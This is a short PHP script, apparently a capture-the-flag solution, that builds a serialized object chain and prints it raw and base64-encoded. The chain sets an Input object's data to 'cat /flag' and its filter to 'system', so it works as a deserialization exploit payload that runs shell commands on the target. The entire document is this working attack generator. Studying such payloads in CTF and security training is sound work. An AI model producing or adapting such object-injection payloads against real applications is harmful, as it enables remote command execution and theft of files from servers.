<?php
class Report
{
    private $title="1";         
    private $rows = array(); 
    public function set_rows($target)//我自己加的，方便给private属性赋值
    {
        $this->rows['1']=$target;
    }
}

class Input
{
    private $data = array("nickname"=>"cat /flag");   
    private $filters = array("system");
}

$report=new Report();
$input=new Input();
$arr=["driver"=>$report,"prefix"=>"让世界闪亮起来吧！"];
$report->set_rows(["owner"=>$input]);
echo serialize($arr);
echo "\n".base64_encode(serialize($arr));